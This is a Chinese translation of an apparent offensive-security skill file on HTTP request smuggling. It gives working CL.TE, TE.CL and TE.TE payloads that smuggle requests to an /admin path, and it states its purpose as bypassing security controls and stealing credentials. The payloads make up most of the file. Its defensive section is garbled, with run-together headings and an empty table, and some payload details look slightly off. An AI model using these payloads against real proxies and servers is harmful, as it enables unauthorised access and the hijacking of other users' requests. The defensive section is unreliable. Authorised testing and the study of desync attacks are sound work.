---
name: http-request-smuggling
title: HTTP 请求走私（去同步攻击）
description: 利用反向代理与后端服务器在解析 HTTP 请求方式上的差异（Content-Length 与 Transfer-Encoding）。本技能详细说明 CL.TE、TE.CL 与 TE.TE 攻击，用于绕过安全控制、窃取凭据并执行未授权操作。
platforms: [all]
severity_hint: 按实际影响评估（原难度：expert）
tags: [http-request-smuggling, cl-te, te-cl, desync, web-vulnerabilities, portswigger, proxy-bypass]
source: https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/web-vulnerabilities/http-request-smuggling/SKILL.md
license: Apache-2.0
author: CyberSkills-Elite
---

# HTTP 请求走私（去同步攻击）

## 使用场景
- 在测试位于反向代理、负载均衡器或 CDN（例如 Cloudflare、HAProxy、AWS ALB）之后的 Web 应用程序时。
- 用于绕过 WAF、未授权访问隐藏的管理面板，或劫持共享同一持久连接的其他用户的请求。


## 前置条件
- 目标环境的授权范围与交战规则
- 在攻击/分析平台上安装了适当的工具
- 理解目标技术栈与架构
- 准备好用于记录发现与证据的文档模板

## 工作流程

### 阶段 1：识别基础设施（CL.TE 或 TE.CL）

```http
# 概念：发送重叠的头部以观察超时行为 # 测试 CL.TE（前端使用 Content-Length，后端使用 Transfer-Encoding）
POST / HTTP/1.1
Host: example.com
Transfer-Encoding: chunked
Content-Length: 4

1
Z
Q
```
*（如果后端按 TE 解析，它会处理 `1\r\nZ`，然后等待分块终止符 `0`，从而导致超时）*

### 阶段 2：利用 CL.TE 走私一个请求

```http
# POST / HTTP/1.1
Host: example.com
Content-Length: 44
Transfer-Encoding: chunked

0

GET /admin HTTP/1.1
Host: example.com


```
*（前端看到 Content-Length 为 44，转发整个数据块。后端看到分块 `0`，结束第一个请求，并将 `GET /admin` 视为下一个用户请求的开头）*

### 阶段 3：利用 TE.CL 走私一个请求

```http
# POST / HTTP/1.1
Host: example.com
Content-Length: 4
Transfer-Encoding: chunked

12
GET /admin HTTP/1.1
0


```
*（前端看到 TE，解析分块直到 `0\r\n\r\n`。后端看到 Content-Length `4`（`12\r\n`），并将 `GET /admin...` 留在缓冲区中供下一个请求使用）。*

### 阶段 4：利用 TE.TE（混淆 Transfer-Encoding）

```http
# POST / HTTP/1.1
Host: example.com
Content-Length: 44
Transfer-Encoding: chunked
Transfer-Encoding: xchunked

0

GET /admin HTTP/1.1
Host: example.com


```
*（代理 1 接受第一个 TE，代理 2 忽略畸形的 TE 并回退到 CL，导致去同步）。*

#### 决策点 🔀
```mermaid
flowchart TD
    A[Send Timeout Test ] --> B{Timeout Triggered? }
    B -->|Yes| C[Determine TE vs CL ]
    B -->|No| D[App Not Vulnerable ]
    C --> E[Craft Smuggled Req ]
```

## 🔵 蓝队检测与防御
- **仅使用 HTTP/2**：**Web 应用防火墙（WAF）配置**：**规范化歧义请求**：关键概念
| 概念 | 描述 |
|---------|-------------|
## 输出格式
```
HTTP 请求走私 —— 评估报告
============================================================
目标：[目标标识]
评估人员：[操作员姓名]
日期：[评估日期]
范围：[授权范围]
MITRE ATT&CK：[相关技术 ID]

发现摘要：
  [发现 1]：[严重程度] — [简要描述]
  [发现 2]：[严重程度] — [简要描述]

详细结果：
  阶段 1：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

  阶段 2：[阶段名称]
    - 结果：[结果]
    - 证据：[截图/日志引用]
    - 影响：[业务影响评估]

风险评级：[严重/高/中/低/信息]
建议：
  1. [立即修复步骤]
  2. [长期加固措施]
  3. [监控/检测改进]
```


## 📚 共享资源
> 关于适用于所有漏洞类别的跨领域方法论，请参阅：
> - [`_shared/references/elite-chaining-strategy.md`](../_shared/references/elite-chaining-strategy.md) — 漏洞利用链方法论与高赏金链式组合模式
> - [`_shared/references/elite-report-writing.md`](../_shared/references/elite-report-writing.md) — 面向 HackerOne 优化的报告写作、CWE 快速参考
> - [`_shared/references/real-world-bounties.md`](../_shared/references/real-world-bounties.md) — 按漏洞类别整理的已披露真实赏金案例

## 参考资料
- PortSwigger：[HTTP Request Smuggling](https://portswigger.net/web-security/request-smuggling)
- DEFCON 27：[HTTP Desync Attacks (James Kettle)](https://www.youtube.com/watch?v=wRw3O6gS8yU)

---

> 来源：[awesome-offensive-security-skills](https://github.com/akashrpatil/awesome-offensive-security-skills/blob/main/skills/penetration-testing/web-vulnerabilities/http-request-smuggling/SKILL.md)
> 作者：CyberSkills-Elite；许可证：Apache-2.0
> 本文件为中文逐句翻译；代码块、命令、Payload、URL 与专有名词保持原文，结构未做删改。
